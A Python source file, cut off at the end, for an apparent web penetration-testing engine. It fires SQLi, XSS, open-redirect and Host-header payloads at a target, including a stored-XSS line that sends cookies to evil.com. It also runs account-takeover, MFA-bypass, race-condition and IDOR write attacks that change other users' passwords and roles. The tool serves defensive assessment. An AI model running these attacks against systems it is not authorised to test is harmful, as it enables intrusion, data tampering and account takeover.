"""
Attack Simulation Engine
Covers two distinct roles:
  1. Exploit confirmed scanner findings (multi-step chained attacks)
  2. Cover what the scanner cannot — business-logic, session abuse,
     multi-step flows, second-order injection, race conditions, etc.
"""

import asyncio
import time
import uuid
from typing import Any, Callable, Dict, List, Optional
from urllib.parse import urljoin, urlparse

import sys
import os
sys.path.append(os.path.join(os.path.dirname(__file__), '..', '..'))

from shared.models import ScanConfig, TestResult, TestStatus, VulnerabilityLevel
from shared.utils import get_logger, SecurityHTTPClient, get_response_error, enrich_results

logger = get_logger(__name__)


class SimulatorEngine:
    """
    Attack simulation engine.

    Scenarios
    ---------
    basic_attacks       : Exploit scanner-confirmed low-hanging fruit
    advanced_attacks    : Chained / multi-step exploits on scanner findings
    penetration_testing : Business-logic & blind-spot coverage the scanner misses
    """

    async def execute_simulation(
        self,
        config: ScanConfig,
        scenarios: List[str],
        simulation_id: str,
        progress_callback: Optional[Callable[[Dict[str, Any]], None]] = None,
    ) -> List[TestResult]:
        logger.info(f"Starting simulation {simulation_id} for {config.target_url}")
        results: List[TestResult] = []

        scenario_map = {
            "basic_attacks":      self._simulate_basic_attacks,
            "advanced_attacks":   self._simulate_advanced_attacks,
            "penetration_testing": self._simulate_penetration_testing,
        }

        state = {"completed": 0, "total": max(1, len(scenarios)), "tests_run": 0, "vulns_found": 0}

        async def _run_scenario(scenario: str):
            fn = scenario_map.get(scenario)
            if not fn:
                logger.warning(f"Unknown scenario: {scenario}")
                return []
            if progress_callback:
                progress_callback({
                    "current_task": scenario,
                    "progress": round((state["completed"] / state["total"]) * 90.0, 1),
                    "tests_run": state["tests_run"],
                    "vulns_found": state["vulns_found"],
                    "event": f"[simulator] Running {scenario}...",
                })
            try:
                out = await fn(config, simulation_id)
            except Exception as e:
                logger.error(f"Scenario {scenario} failed: {e}")
                out = []
            state["completed"] += 1
            state["tests_run"] += len(out)
            issues = sum(1 for r in out if r.is_security_issue())
            state["vulns_found"] += issues
            if progress_callback:
                progress_callback({
                    "current_task": scenario,
                    "progress": round((state["completed"] / state["total"]) * 95.0, 1),
                    "tests_run": state["tests_run"],
                    "vulns_found": state["vulns_found"],
                    "event": f"[simulator] {scenario}: {len(out)} check(s), {issues} issue(s)",
                })
            return out

        batches = await asyncio.gather(*[_run_scenario(s) for s in scenarios])
        results = enrich_results([r for batch in batches for r in batch])

        logger.info(f"Simulation {simulation_id} completed — {len(results)} results")
        return results

    #--- Helpers ---

    def _result(
        self,
        simulation_id: str,
        tag: str,
        category: str,
        test_name: str,
        status: TestStatus,
        target_url: str,
        method: str = "GET",
        vulnerability_level: VulnerabilityLevel = None,
        payload: str = None,
        response_code: int = None,
        response_time: float = None,
        details: str = None,
        recommendations: str = None,
    ) -> TestResult:
        return TestResult(
            id=f"{simulation_id}-{tag}-{uuid.uuid4().hex[:8]}",
            category=category,
            test_name=test_name,
            status=status,
            vulnerability_level=vulnerability_level,
            target_url=target_url,
            method=method,
            payload=payload,
            response_code=response_code,
            response_time=response_time,
            service_name="simulator",
            details=details,
            recommendations=recommendations,
        )

    def _is_blocked(self, resp) -> bool:
        code = getattr(resp, "status", 0)
        body = getattr(resp, "text_content", "").lower()
        return code in (403, 429) or any(
            w in body for w in ("access denied", "blocked", "forbidden", "waf", "captcha")
        )

    #--- Basic Attacks ---

    async def _simulate_basic_attacks(
        self, config: ScanConfig, simulation_id: str
    ) -> List[TestResult]:
        results: List[TestResult] = []
        ic = config.get_intensity_config()

        async with SecurityHTTPClient(config) as client:

            #--- Error-based SQLi confirmation ---
            sqli_confirm_payloads = ["'", "''", "' OR '1'='1", "1; SELECT 1"]
            sqli_targets = [
                ("/api/search/", "q", "GET", "query"),
                ("/api/users/", "id", "GET", "query"),
                ("/api/products/", "id", "GET", "query"),
                ("/api/auth/login/", "username", "POST", "form"),
            ]
            if ic["max_payloads"]:
                sqli_confirm_payloads = sqli_confirm_payloads[: ic["max_payloads"]]

            for endpoint, field, method, inject_as in sqli_targets:
                for payload in sqli_confirm_payloads:
                    t0 = time.time()
                    try:
                        resp = await client.make_async_request(
                            method, endpoint, payload,
                            inject_as=inject_as, field_name=field,
                        )
                        elapsed = time.time() - t0
                        err = get_response_error(resp)
                        code = getattr(resp, "status", 0)
                        body = getattr(resp, "text_content", "").lower()
                        db_errors = [
                            "sql syntax", "mysql_fetch", "pg_query", "ora-",
                            "sqlite3", "odbc", "unclosed quotation",
                        ]
                        if err:
                            st, lvl, detail = TestStatus.ERROR, None, err
                        elif self._is_blocked(resp):
                            st, lvl, detail = TestStatus.BLOCKED, None, f"SQLi probe blocked on {endpoint}"
                        elif any(e in body for e in db_errors):
                            st = TestStatus.VULNERABLE
                            lvl = VulnerabilityLevel.HIGH
                            detail = f"DB error leaked — SQLi confirmed at {endpoint} [{field}]"
                        elif code == 500:
                            st = TestStatus.VULNERABLE
                            lvl = VulnerabilityLevel.MEDIUM
                            detail = f"500 on SQLi probe at {endpoint} [{field}] — possible injection point"
                        else:
                            st, lvl, detail = TestStatus.PASSED, None, f"No SQLi indicator at {endpoint}"
                    except Exception as e:
                        elapsed = 0.0
                        st, lvl, detail = TestStatus.ERROR, None, str(e)
                        resp = None

                    results.append(self._result(
                        simulation_id, "sqli",
                        "SQL Injection — Exploit Confirmation",
                        f"SQLi probe {method} {endpoint} [{field}]",
                        st, urljoin(config.target_url, endpoint), method,
                        lvl, payload, getattr(resp, "status", None),
                        elapsed if resp else None, detail,
                        "Use parameterised queries; never concatenate user input into SQL",
                    ))

            #--- Reflected XSS confirmation ---
            xss_payloads = [
                "<script>alert(1)</script>",
                '"><img src=x onerror=alert(1)>',
                "javascript:alert(1)",
            ]
            xss_targets = [
                ("/api/search/", "q", "GET", "query"),
                ("/search", "q", "GET", "query"),
                ("/api/feedback/", "message", "POST", "form"),
            ]
            if ic["max_payloads"]:
                xss_payloads = xss_payloads[: ic["max_payloads"]]

            for endpoint, field, method, inject_as in xss_targets:
                for payload in xss_payloads:
                    t0 = time.time()
                    try:
                        resp = await client.make_async_request(
                            method, endpoint, payload,
                            inject_as=inject_as, field_name=field,
                        )
                        elapsed = time.time() - t0
                        err = get_response_error(resp)
                        body = getattr(resp, "text_content", "")
                        lower_body = body.lower()
                        is_html_xss = any(
                            frag in lower_body
                            for frag in ("<script", "onerror=", "onload=", "<svg", "<img src=x")
                        )
                        is_uri_xss = (
                            payload.lower().startswith("javascript:")
                            and any(
                                attr in lower_body
                                for attr in (
                                    f'href="{payload.lower()}',
                                    f"href='{payload.lower()}",
                                    f'src="{payload.lower()}',
                                    f"src='{payload.lower()}",
                                    f'action="{payload.lower()}',
                                )
                            )
                        )
                        if err:
                            st, lvl, detail = TestStatus.ERROR, None, err
                        elif self._is_blocked(resp):
                            st, lvl, detail = TestStatus.BLOCKED, None, f"XSS probe blocked on {endpoint}"
                        elif ("<" in payload and payload in body) or is_html_xss or is_uri_xss:
                            st = TestStatus.VULNERABLE
                            lvl = VulnerabilityLevel.HIGH
                            detail = f"Reflected XSS confirmed — payload echoed unencoded at {endpoint}"
                        else:
                            st, lvl, detail = TestStatus.PASSED, None, f"XSS payload not reflected in executable context at {endpoint}"
                    except Exception as e:
                        elapsed = 0.0
                        st, lvl, detail = TestStatus.ERROR, None, str(e)
                        resp = None

                    results.append(self._result(
                        simulation_id, "xss",
                        "XSS — Exploit Confirmation",
                        f"XSS probe {method} {endpoint} [{field}]",
                        st, urljoin(config.target_url, endpoint), method,
                        lvl, payload, getattr(resp, "status", None),
                        elapsed if resp else None, detail,
                        "Encode all output; enforce strict CSP; use HTTPOnly cookies",
                    ))

            #--- Open redirect ---
            redirect_payloads = [
                "https://evil.com",
                "//evil.com",
                "/\\evil.com",
                "https://evil.com%2F@legitimate.com",
            ]
            redirect_params = [
                ("/api/auth/logout/", "next"),
                ("/api/auth/login/",  "redirect"),
                ("/redirect",         "url"),
                ("/goto",             "to"),
            ]
            for endpoint, param in redirect_params:
                for payload in redirect_payloads[:2]:
                    t0 = time.time()
                    try:
                        resp = await client.make_async_request(
                            "GET", endpoint, payload,
                            inject_as="query", field_name=param,
                            allow_redirects=False,
                        )
                        elapsed = time.time() - t0
                        err = get_response_error(resp)
                        code = getattr(resp, "status", 0)
                        location = (getattr(resp, "headers", {}) or {}).get("location", "")
                        parsed_loc = urlparse(location.strip()) if location else None
                        loc_host = (parsed_loc.hostname or "").lower() if parsed_loc else ""
                        is_external_redirect = (
                            bool(location)
                            and (
                                loc_host == "evil.com"
                                or loc_host.endswith(".evil.com")
                                or location.lstrip().startswith("//evil.com")
                            )
                        )
                        if err:
                            st, lvl, detail = TestStatus.ERROR, None, err
                        elif code in (301, 302, 303, 307, 308) and is_external_redirect:
                            st = TestStatus.VULNERABLE
                            lvl = VulnerabilityLevel.MEDIUM
                            detail = f"Open redirect confirmed — Location: {location}"
                        else:
                            st, lvl, detail = TestStatus.PASSED, None, f"No open redirect at {endpoint}?{param}"
                    except Exception as e:
                        elapsed = 0.0
                        st, lvl, detail = TestStatus.ERROR, None, str(e)
                        resp = None

                    results.append(self._result(
                        simulation_id, "redirect",
                        "Open Redirect",
                        f"Open redirect {endpoint} [{param}]",
                        st, urljoin(config.target_url, endpoint), "GET",
                        lvl, payload, getattr(resp, "status", None),
                        elapsed if resp else None, detail,
                        "Validate redirect targets against an allowlist; never reflect raw user input as Location",
                    ))

            #--- Host header injection ---
            host_payloads = [
                "evil.com",
                "evil.com:80",
                "legitimate.com.evil.com",
            ]
            for payload in host_payloads:
                t0 = time.time()
                try:
                    resp = await client.make_async_request(
                        "GET", "/api/password-reset/",
                        headers={"Host": payload},
                    )
                    elapsed = time.time() - t0
                    err = get_response_error(resp)
                    body = getattr(resp, "text_content", "").lower()
                    if err:
                        st, lvl, detail = TestStatus.ERROR, None, err
                    elif payload.lower() in body:
                        st = TestStatus.VULNERABLE
                        lvl = VulnerabilityLevel.HIGH
                        detail = f"Host header reflected in response body — password-reset link poisoning possible"
                    else:
                        st, lvl, detail = TestStatus.PASSED, None, "Host header not reflected"
                except Exception as e:
                    elapsed = 0.0
                    st, lvl, detail = TestStatus.ERROR, None, str(e)
                    resp = None

                results.append(self._result(
                    simulation_id, "hosthdr",
                    "Host Header Injection",
                    f"Host header injection [{payload}]",
                    st, urljoin(config.target_url, "/api/password-reset/"), "GET",
                    lvl, payload, getattr(resp, "status", None),
                    elapsed if resp else None, detail,
                    "Validate Host header against a whitelist; never use it to build URLs",
                ))

        return results

    #--- Advanced Attacks ---

    async def _simulate_advanced_attacks(
        self, config: ScanConfig, simulation_id: str
    ) -> List[TestResult]:
        results: List[TestResult] = []

        async with SecurityHTTPClient(config) as client:

            #--- Second-order SQLi ---
            poison_username = "admin'--"
            t0 = time.time()
            try:
                reg_resp = await client.make_async_request(
                    "POST", "/api/auth/register/",
                    json_body={
                        "username": poison_username,
                        "email": "sim_probe@example.com",
                        "password": "Probe!2024",
                    },
                    inject_as="json",
                )
                lookup_resp = await client.make_async_request(
                    "GET", "/api/users/",
                    payload=poison_username,
                    inject_as="query", field_name="username",
                )
                elapsed = time.time() - t0
                body = getattr(lookup_resp, "text_content", "").lower()
                db_errors = ["sql syntax", "mysql_fetch", "pg_query", "ora-", "sqlite3"]
                if any(e in body for e in db_errors):
                    st = TestStatus.VULNERABLE
                    lvl = VulnerabilityLevel.CRITICAL
                    detail = "Second-order SQLi confirmed — stored payload triggered DB error on retrieval"
                elif getattr(lookup_resp, "status", 0) == 500:
                    st = TestStatus.VULNERABLE
                    lvl = VulnerabilityLevel.HIGH
                    detail = "Second-order SQLi likely — 500 on retrieval of stored payload"
                else:
                    st, lvl, detail = TestStatus.PASSED, None, "No second-order SQLi indicator"
            except Exception as e:
                elapsed = 0.0
                st, lvl, detail = TestStatus.ERROR, None, str(e)

            results.append(self._result(
                simulation_id, "2nd-sqli",
                "Second-Order SQL Injection",
                "Store SQLi payload then trigger retrieval",
                st, urljoin(config.target_url, "/api/auth/register/"), "POST",
                lvl, poison_username, None, elapsed, detail,
                "Parameterise every query that reads stored data, not just input-time queries",
            ))

            #--- Stored XSS retrieval ---
            xss_payload = "<script>document.location='https://evil.com?c='+document.cookie</script>"
            t0 = time.time()
            try:
                post_resp = await client.make_async_request(
                    "POST", "/api/comments/",
                    json_body={"content": xss_payload, "post_id": 1},
                    inject_as="json",
                )
                get_resp = await client.make_async_request("GET", "/api/comments/")
                elapsed = time.time() - t0
                body = getattr(get_resp, "text_content", "")
                if xss_payload in body:
                    st = TestStatus.VULNERABLE
                    lvl = VulnerabilityLevel.CRITICAL
                    detail = "Stored XSS confirmed — payload persisted and returned unencoded"
                elif "<script" in body.lower():
                    st = TestStatus.VULNERABLE
                    lvl = VulnerabilityLevel.HIGH
                    detail = "Possible stored XSS — <script> tag present in comments response"
                else:
                    st, lvl, detail = TestStatus.PASSED, None, "XSS payload not stored or was encoded"
            except Exception as e:
                elapsed = 0.0
                st, lvl, detail = TestStatus.ERROR, None, str(e)

            results.append(self._result(
                simulation_id, "stored-xss",
                "Stored XSS",
                "POST XSS payload then GET rendering page",
                st, urljoin(config.target_url, "/api/comments/"), "POST",
                lvl, xss_payload, None, elapsed, detail,
                "HTML-encode all stored user content on output; enforce strict CSP",
            ))

            #--- Session fixation ---
            fixed_session = "FIXED_SESSION_ID_12345"
            t0 = time.time()
            try:
                login_resp = await client.make_async_request(
                    "POST", "/api/auth/login/",
                    json_body={"username": "probe", "password": "probe"},
                    headers={"Cookie": f"sessionid={fixed_session}"},
                    inject_as="json",
                )
                elapsed = time.time() - t0
                set_cookie = (getattr(login_resp, "headers", {}) or {}).get("set-cookie", "")
                if fixed_session in set_cookie or (
                    getattr(login_resp, "status", 0) == 200 and not set_cookie
                ):
                    st = TestStatus.VULNERABLE
                    lvl = VulnerabilityLevel.HIGH
                    detail = "Session fixation possible — server did not rotate session ID after login"
                else:
                    st, lvl, detail = TestStatus.PASSED, None, "Session ID rotated after login"
            except Exception as e:
                elapsed = 0.0
                st, lvl, detail = TestStatus.ERROR, None, str(e)

            results.append(self._result(
                simulation_id, "sess-fix",
                "Session Fixation",
                "Supply fixed session ID before login, check post-login",
                st, urljoin(config.target_url, "/api/auth/login/"), "POST",
                lvl, fixed_session, None, elapsed, detail,
                "Always issue a new session ID on authentication; invalidate pre-auth sessions",
            ))

            #--- Mass assignment / privilege escalation ---
            escalation_bodies = [
                {"role": "admin", "is_admin": True},
                {"permissions": ["read", "write", "admin"]},
                {"user_type": "superuser", "verified": True},
                {"credits": 999999, "subscription": "premium"},
            ]
            for body in escalation_bodies:
                t0 = time.time()
                try:
                    resp = await client.make_async_request(
                        "PUT", "/api/users/profile/",
                        json_body=body, inject_as="json",
                    )
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    resp_body = getattr(resp, "text_content", "").lower()
                    if code == 200 and any(k in resp_body for k in ("admin", "superuser", "premium")):
                        st = TestStatus.VULNERABLE
                        lvl = VulnerabilityLevel.CRITICAL
                        detail = f"Mass assignment accepted — privileged fields written: {list(body.keys())}"
                    elif code in (400, 403, 422):
                        st, lvl, detail = TestStatus.PASSED, None, f"Mass assignment rejected ({code})"
                    else:
                        st, lvl, detail = TestStatus.PASSED, None, f"No privilege escalation indicator ({code})"
                except Exception as e:
                    elapsed = 0.0
                    st, lvl, detail = TestStatus.ERROR, None, str(e)
                    resp = None

                results.append(self._result(
                    simulation_id, "mass-assign",
                    "Mass Assignment / Privilege Escalation",
                    f"PUT privileged fields {list(body.keys())}",
                    st, urljoin(config.target_url, "/api/users/profile/"), "PUT",
                    lvl, str(body), getattr(resp, "status", None) if resp else None,
                    elapsed, detail,
                    "Use explicit allowlists for writable fields; never bind raw request bodies to models",
                ))

            #--- CSRF token bypass ---
            csrf_cases = [
                ("No CSRF token",      {}),
                ("Wrong CSRF token",   {"X-CSRFToken": "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"}),
                ("Empty CSRF token",   {"X-CSRFToken": ""}),
            ]
            for label, extra_headers in csrf_cases:
                t0 = time.time()
                try:
                    resp = await client.make_async_request(
                        "POST", "/api/users/profile/",
                        json_body={"display_name": "csrf_probe"},
                        headers=extra_headers,
                        inject_as="json",
                    )
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    if code == 403:
                        st, lvl, detail = TestStatus.PASSED, None, f"CSRF protection active — {label} rejected"
                    elif code == 200:
                        st = TestStatus.VULNERABLE
                        lvl = VulnerabilityLevel.HIGH
                        detail = f"CSRF bypass — state-changing POST accepted with {label}"
                    else:
                        st, lvl, detail = TestStatus.PASSED, None, f"Response {code} for {label}"
                except Exception as e:
                    elapsed = 0.0
                    st, lvl, detail = TestStatus.ERROR, None, str(e)
                    resp = None

                results.append(self._result(
                    simulation_id, "csrf",
                    "CSRF Token Bypass",
                    label,
                    st, urljoin(config.target_url, "/api/users/profile/"), "POST",
                    lvl, label, getattr(resp, "status", None) if resp else None,
                    elapsed, detail,
                    "Enforce CSRF tokens on all state-changing endpoints; use SameSite=Strict cookies",
                ))

            #--- Authentication flow exploitation ---

            # Password reset → account takeover chain
            t0 = time.time()
            try:
                # Step 1: Request password reset with host header poisoning
                reset_resp = await client.make_async_request(
                    "POST", "/api/auth/password-reset/",
                    raw_body=b'{"email":"admin@example.com"}',
                    headers={
                        "Content-Type": "application/json",
                        "Host": "evil.com",
                        "X-Forwarded-Host": "evil.com",
                    },
                )
                reset_code = getattr(reset_resp, "status", 0)
                reset_body = getattr(reset_resp, "text_content", "").lower()

                if reset_code == 200 and "evil" in reset_body:
                    st = TestStatus.VULNERABLE
                    lvl = VulnerabilityLevel.CRITICAL
                    detail = (
                        "Account takeover via password reset — host header poisoning accepted, "
                        "reset link sent to attacker-controlled domain"
                    )
                elif reset_code == 200:
                    # Step 2: Try to confirm reset with predictable token
                    confirm_resp = await client.make_async_request(
                        "POST", "/api/auth/password-reset/confirm/",
                        raw_body=b'{"token":"000000","new_password":"Hacked!2024"}',
                        headers={"Content-Type": "application/json"},
                    )
                    confirm_code = getattr(confirm_resp, "status", 0)
                    confirm_body = getattr(confirm_resp, "text_content", "").lower()
                    if confirm_code == 200 and any(
                        k in confirm_body for k in ["success", "changed", "reset"]
                    ):
                        st = TestStatus.VULNERABLE
                        lvl = VulnerabilityLevel.CRITICAL
                        detail = "Account takeover — predictable reset token accepted (000000)"
                    else:
                        st, lvl, detail = TestStatus.PASSED, None, (
                            "Password reset flow not exploitable via host poisoning or weak tokens"
                        )
                else:
                    st, lvl, detail = TestStatus.PASSED, None, (
                        f"Password reset endpoint returned {reset_code}"
                    )
                elapsed = time.time() - t0
            except Exception as e:
                elapsed = 0.0
                st, lvl, detail = TestStatus.ERROR, None, str(e)

            results.append(self._result(
                simulation_id, "acct-takeover",
                "Account Takeover — Password Reset Chain",
                "Host poisoning → predictable token → password change",
                st, urljoin(config.target_url, "/api/auth/password-reset/"), "POST",
                lvl, "Host:evil.com + token:000000", None, elapsed, detail,
                "Use server-configured base URL for reset links; "
                "use cryptographically random tokens; expire after single use",
            ))

            # MFA bypass → access protected resource chain
            t0 = time.time()
            try:
                # Step 1: Login without MFA verification
                login_resp = await client.make_async_request(
                    "POST", "/api/auth/login/",
                    raw_body=b'{"username":"probe","password":"probe"}',
                    headers={"Content-Type": "application/json"},
                )
                login_code = getattr(login_resp, "status", 0)
                login_body = getattr(login_resp, "text_content", "")

                # Extract token if present
                import json as json_mod
                token = None
                if login_code == 200:
                    try:
                        login_data = json_mod.loads(login_body)
                        token = (
                            login_data.get("token")
                            or login_data.get("access_token")
                            or login_data.get("jwt")
                        )
                    except Exception:
                        pass

                if token:
                    # Step 2: Skip MFA and access protected resource
                    profile_resp = await client.make_async_request(
                        "GET", "/api/users/profile/",
                        headers={"Authorization": f"Bearer {token}"},
                    )
                    profile_code = getattr(profile_resp, "status", 0)
                    profile_body = getattr(profile_resp, "text_content", "").lower()

                    if profile_code == 200 and any(
                        k in profile_body for k in ["email", "profile", "user_id"]
                    ):
                        st = TestStatus.VULNERABLE
                        lvl = VulnerabilityLevel.CRITICAL
                        detail = (
                            "MFA bypass — accessed protected resource without MFA verification. "
                            "Login issued token without requiring second factor"
                        )
                    elif profile_code in (401, 403):
                        st, lvl, detail = TestStatus.PASSED, None, (
                            "Token requires MFA verification before accessing resources"
                        )
                    else:
                        st, lvl, detail = TestStatus.PASSED, None, (
                            f"MFA chain test — profile returned {profile_code}"
                        )
                else:
                    st, lvl, detail = TestStatus.PASSED, None, (
                        f"Login returned {login_code} — no token to test MFA bypass"
                    )
                elapsed = time.time() - t0
            except Exception as e:
                elapsed = 0.0
                st, lvl, detail = TestStatus.ERROR, None, str(e)

            results.append(self._result(
                simulation_id, "mfa-bypass-chain",
                "MFA Bypass — Login Without Second Factor",
                "Login → skip MFA → access profile",
                st, urljoin(config.target_url, "/api/auth/login/"), "POST",
                lvl, None, None, elapsed, detail,
                "Enforce MFA verification at middleware level; "
                "mark tokens as 'mfa_pending' until verification completes; "
                "block access to all protected resources until MFA is confirmed",
            ))

            # Session fixation → authenticated access chain
            fixed_session = "ATTACKER_SESSION_" + uuid.uuid4().hex[:8]
            t0 = time.time()
            try:
                # Login with a pre-set session cookie
                login_resp = await client.make_async_request(
                    "POST", "/api/auth/login/",
                    raw_body=b'{"username":"probe","password":"probe"}',
                    headers={
                        "Content-Type": "application/json",
                        "Cookie": f"sessionid={fixed_session}; session={fixed_session}",
                    },
                )
                elapsed = time.time() - t0
                login_code = getattr(login_resp, "status", 0)
                set_cookie = (getattr(login_resp, "headers", {}) or {}).get("set-cookie", "")

                if login_code == 200 and fixed_session in set_cookie:
                    st = TestStatus.VULNERABLE
                    lvl = VulnerabilityLevel.HIGH
                    detail = (
                        "Session fixation confirmed — server accepted attacker's "
                        "pre-set session ID after authentication"
                    )
                elif login_code == 200 and not set_cookie:
                    st = TestStatus.VULNERABLE
                    lvl = VulnerabilityLevel.MEDIUM
                    detail = (
                        "Possible session fixation — no new session cookie issued after login"
                    )
                elif login_code == 200 and fixed_session not in set_cookie:
                    st, lvl, detail = TestStatus.PASSED, None, (
                        "Session correctly regenerated after login"
                    )
                else:
                    st, lvl, detail = TestStatus.PASSED, None, (
                        f"Session fixation test returned {login_code}"
                    )
            except Exception as e:
                elapsed = 0.0
                st, lvl, detail = TestStatus.ERROR, None, str(e)

            results.append(self._result(
                simulation_id, "sess-fix-chain",
                "Session Fixation — Pre-auth to Post-auth",
                "Set session before login → check if preserved after auth",
                st, urljoin(config.target_url, "/api/auth/login/"), "POST",
                lvl, fixed_session, None, elapsed, detail,
                "Always regenerate session ID on authentication state change; "
                "invalidate all pre-authentication session data",
            ))

        return results

    #--- Penetration Testing ---

    async def _simulate_penetration_testing(
        self, config: ScanConfig, simulation_id: str
    ) -> List[TestResult]:
        results: List[TestResult] = []

        async with SecurityHTTPClient(config) as client:

            #--- Race condition ---
            race_endpoint = "/api/coupons/redeem/"
            race_body = {"code": "SAVE10", "user_id": 1}
            concurrency = 10
            t0 = time.time()
            try:
                tasks = [
                    client.make_async_request(
                        "POST", race_endpoint,
                        json_body=dict(race_body),
                        inject_as="json",
                    )
                    for _ in range(concurrency)
                ]
                responses = await asyncio.gather(*tasks, return_exceptions=True)
                elapsed = time.time() - t0
                successes = sum(
                    1 for r in responses
                    if not isinstance(r, Exception) and getattr(r, "status", 0) == 200
                )
                if successes > 1:
                    st = TestStatus.VULNERABLE
                    lvl = VulnerabilityLevel.HIGH
                    detail = (
                        f"Race condition confirmed — {successes}/{concurrency} "
                        f"concurrent redemptions succeeded"
                    )
                else:
                    st, lvl, detail = TestStatus.PASSED, None, (
                        f"Race condition not triggered — only {successes}/{concurrency} succeeded"
                    )
            except Exception as e:
                elapsed = 0.0
                st, lvl, detail = TestStatus.ERROR, None, str(e)

            results.append(self._result(
                simulation_id, "race",
                "Race Condition",
                f"Concurrent coupon redemption x{concurrency}",
                st, urljoin(config.target_url, race_endpoint), "POST",
                lvl, str(race_body), None, elapsed, detail,
                "Use database-level atomic operations or distributed locks for one-time actions",
            ))

            #--- IDOR — multi-step access control exploitation ---
            idor_endpoints = [
                ("/api/users/{id}/",          "User profile"),
                ("/api/orders/{id}/",         "Order details"),
                ("/api/invoices/{id}/",       "Invoice"),
                ("/api/messages/{id}/",       "Private message"),
                ("/api/documents/{id}/",      "Document"),
            ]
            for template, label in idor_endpoints:
                vulnerable_ids: list = []
                for obj_id in range(1, 6):
                    endpoint = template.replace("{id}", str(obj_id))
                    t0 = time.time()
                    try:
                        resp = await client.make_async_request("GET", endpoint)
                        elapsed = time.time() - t0
                        code = getattr(resp, "status", 0)
                        if code == 200:
                            vulnerable_ids.append(obj_id)
                    except Exception:
                        pass

                if vulnerable_ids:
                    st = TestStatus.VULNERABLE
                    lvl = VulnerabilityLevel.HIGH
                    detail = f"IDOR — {label} accessible without ownership check: IDs {vulnerable_ids}"
                else:
                    st, lvl, detail = TestStatus.PASSED, None, f"IDOR not detected for {label}"

                results.append(self._result(
                    simulation_id, "idor",
                    "IDOR — Object Enumeration",
                    f"Enumerate {label} IDs 1-5",
                    st, urljoin(config.target_url, template.replace("{id}", "1")), "GET",
                    lvl, None, None, None, detail,
                    "Enforce object-level authorisation on every endpoint; use UUIDs instead of sequential IDs",
                ))

            #--- IDOR — cross-user data modification ---
            idor_modify_targets = [
                ("/api/users/{id}/", "PUT",
                 {"email": "attacker@evil.com"},
                 "Modify another user's email"),
                ("/api/users/{id}/password/", "PUT",
                 {"new_password": "Hacked!2024"},
                 "Change another user's password"),
                ("/api/orders/{id}/", "PUT",
                 {"shipping_address": "Attacker St 1"},
                 "Modify another user's order"),
                ("/api/orders/{id}/cancel/", "POST",
                 {}, "Cancel another user's order"),
                ("/api/users/{id}/role/", "PUT",
                 {"role": "admin"},
                 "Escalate another user to admin"),
            ]
            for template, method, body, label in idor_modify_targets:
                for obj_id in ["1", "2", "3"]:
                    endpoint = template.replace("{id}", obj_id)
                    t0 = time.time()
                    try:
                        resp = await client.make_async_request(
                            method, endpoint,
                            json_body=body,
                            inject_as="json",
                        )
                        elapsed = time.time() - t0
                        code = getattr(resp, "status", 0)
                        resp_body = getattr(resp, "text_content", "").lower()

                        if code in (200, 201, 204):
                            change_indicators = [
                                "updated", "success", "modified", "changed",
                                "email", "password", "role", "admin",
                            ]
                            confirmed = any(k in resp_body for k in change_indicators)
                            if confirmed:
                                st = TestStatus.VULNERABLE
                                lvl = VulnerabilityLevel.CRITICAL
                                detail = (
                                    f"IDOR write confirmed — {label} for user ID {obj_id}: "
                                    f"modification accepted with confirmation"
                                )
                            else:
                                st = TestStatus.VULNERABLE
                                lvl = VulnerabilityLevel.HIGH
                                detail = (
                                    f"IDOR write possible — {label} for user ID {obj_id}: "
                                    f"{method} returned {code}"
                                )
                        elif code in (401, 403):
                            st, lvl, detail = TestStatus.PASSED, None, (
                                f"Write access denied ({code}) for {label} ID {obj_id}"
                            )
                        elif code == 404:
                            st, lvl, detail = TestStatus.PASSED, None, (
                                f"Endpoint not found for {label}"
                            )
                        else:
                            st, lvl, detail = TestStatus.PASSED, None, (
                                f"Response {code} for IDOR write: {label}"
                            )
                    except Exception as e:
                        elapsed = 0.0
                        st, lvl, detail = TestStatus.ERROR, None, str(e)
                        resp = None

                    results.append(self._result(
                        simulation_id, "idor-write",
                        "IDOR — Cross-User Data Modification",
                        f"{label} (ID: {obj_id})",
                        st, urljoin(config.target_url, endpoint), method,
                        lvl, str(body), getattr(resp, "status", None) if resp else None,
                        elapsed, detail,
                        "Verify resource ownership on every write operation; "
                        "implement row-level security; log unauthorized modification attempts",
                    ))

            #--- Privilege escalation chain (register → escalate → access admin) ---
            t0 = time.time()
            try:
                # Step 1: Register a normal user
                reg_resp = await client.make_async_request(
                    "POST", "/api/auth/register/",
                    json_body={
                        "username": f"escalation_probe_{uuid.uuid4().hex[:8]}",
                        "email": "probe@attacker.com",
                        "password": "Probe!2024",
                        "role": "admin",
                        "is_admin": True,
                    },
                    inject_as="json",
                )
                reg_code = getattr(reg_resp, "status", 0)
                reg_body = getattr(reg_resp, "text_content", "").lower()

                # Step 2: Check if admin role was accepted during registration
                if reg_code in (200, 201) and any(
                    k in reg_body for k in ("admin", "role", "token")
                ):
                    # Step 3: Try accessing admin endpoint
                    token = None
                    if "token" in reg_body:
                        import json as json_mod
                        try:
                            reg_data = json_mod.loads(getattr(reg_resp, "text_content", "{}"))
                            token = reg_data.get("token") or reg_data.get("access_token")
                        except Exception:
                            pass

                    admin_headers = {}
                    if token:
                        admin_headers["Authorization"] = f"Bearer {token}"

                    admin_resp = await client.make_async_request(
                        "GET", "/api/admin/",
                        headers=admin_headers,
                    )
                    admin_code = getattr(admin_resp, "status", 0)
                    admin_body = getattr(admin_resp, "text_content", "").lower()

                    if admin_code == 200 and any(
                        k in admin_body for k in ("admin", "dashboard", "users", "config")
                    ):
                        st = TestStatus.VULNERABLE
                        lvl = VulnerabilityLevel.CRITICAL
                        detail = (
                            "Full privilege escalation chain confirmed: "
                            "Register with role=admin → Access admin panel"
                        )
                    else:
                        st = TestStatus.VULNERABLE
                        lvl = VulnerabilityLevel.HIGH
                        detail = (
                            "Registration accepted admin role field (mass assignment) "
                            "but admin access not confirmed"
                        )
                else:
                    st, lvl, detail = TestStatus.PASSED, None, (
                        "Registration correctly rejected privileged fields or endpoint absent"
                    )
                elapsed = time.time() - t0
            except Exception as e:
                elapsed = 0.0
                st, lvl, detail = TestStatus.ERROR, None, str(e)

            results.append(self._result(
                simulation_id, "priv-chain",
                "Privilege Escalation Chain",
                "Register with admin role → Access admin panel",
                st, urljoin(config.target_url, "/api/auth/register/"), "POST",
                lvl, "role=admin,is_admin=true", None, elapsed, detail,
                "Filter all privileged fields during registration; "
                "assign roles through separate admin-only workflows; "
